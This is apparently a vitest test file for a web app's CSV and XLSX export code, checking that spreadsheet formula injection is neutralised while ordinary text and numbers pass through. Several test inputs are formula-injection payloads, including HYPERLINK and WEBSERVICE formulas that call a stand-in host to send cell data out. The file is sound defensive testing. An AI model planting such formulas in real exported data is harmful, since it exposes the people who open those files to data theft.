import { describe, expect, it } from 'vitest';
import { rowsToCsv } from '@/components/graph/explore/csv';
import { tableToCsv, tableToXlsx, usersToCsv } from '@/components/settings/users-table/users-table-export';
import { escapeCsvField, neutralizeFormula } from './csv-field';

describe('neutralizeFormula (#904, G6)', () => {
  it('keeps a spreadsheet from reading a field as a formula', () => {
    expect(neutralizeFormula('=1+1')).toBe("'=1+1");
    expect(neutralizeFormula('+cmd')).toBe("'+cmd");
    expect(neutralizeFormula('-2+3')).toBe("'-2+3");
    expect(neutralizeFormula('-1,2+3')).toBe("'-1,2+3");
    expect(neutralizeFormula('-$5+A1')).toBe("'-$5+A1");
    expect(neutralizeFormula('-5%*A1')).toBe("'-5%*A1");
    expect(neutralizeFormula('@SUM(A1)')).toBe("'@SUM(A1)");
    expect(neutralizeFormula('\t=1')).toBe("'\t=1");
    expect(neutralizeFormula('\r=1')).toBe("'\r=1");
  });

  it('leaves text and plain numbers as they are', () => {
    expect(neutralizeFormula('Ada Lovelace')).toBe('Ada Lovelace');
    expect(neutralizeFormula('-12.5')).toBe('-12.5');
    expect(neutralizeFormula('-12,5')).toBe('-12,5');
    expect(neutralizeFormula('+3')).toBe('+3');
    expect(neutralizeFormula('1e-3')).toBe('1e-3');
    expect(neutralizeFormula('-12.5%')).toBe('-12.5%');
    expect(neutralizeFormula('-1,234.56')).toBe('-1,234.56');
    expect(neutralizeFormula('-1 234,56')).toBe('-1 234,56');
    expect(neutralizeFormula('-$5')).toBe('-$5');
    expect(neutralizeFormula('+€1,200.00')).toBe('+€1,200.00');
    expect(neutralizeFormula('-5 €')).toBe('-5 €');
    expect(neutralizeFormula('')).toBe('');
  });
});

describe('escapeCsvField (#904, G6)', () => {
  it('prefixes a formula and quotes per RFC 4180', () => {
    expect(escapeCsvField('=1+1')).toBe("'=1+1");
    expect(escapeCsvField('=HYPERLINK("https://x.test/?"&A1,"a")')).toBe(
      '"\'=HYPERLINK(""https://x.test/?""&A1,""a"")"',
    );
    expect(escapeCsvField('Paris, France')).toBe('"Paris, France"');
  });

  it('quotes a field holding another separator', () => {
    expect(escapeCsvField('a;b', ';')).toBe('"a;b"');
  });
});

describe('the CSV exports (#904, G6)', () => {
  it('graph explore results', () => {
    const csv = rowsToCsv([{ id: 'name', label: 'Name' }], [
      { name: { type: 'literal', value: '=WEBSERVICE("https://x.test")' } },
    ] as never);
    expect(csv.split('\r\n')[1]).toBe('"\'=WEBSERVICE(""https://x.test"")"');
  });

  it('users and Nexus tables', () => {
    const csv = usersToCsv([{ name: '=1+1', email: '@x', role: 'Member', groups: '' }]);
    expect(csv.split('\r\n')[1]).toBe("'=1+1,'@x,Member,");
    expect(tableToCsv(['a'], [['-1+1']])).toBe("a\r\n'-1+1");
  });

  it('an exported workbook cell from user data is a string, never a formula', () => {
    const text = new TextDecoder().decode(tableToXlsx(['a'], [['=WEBSERVICE("https://x.test")']], 'T'));
    expect(text).toContain('t="inlineStr"');
    expect(text).not.toContain('<f>');
  });
});
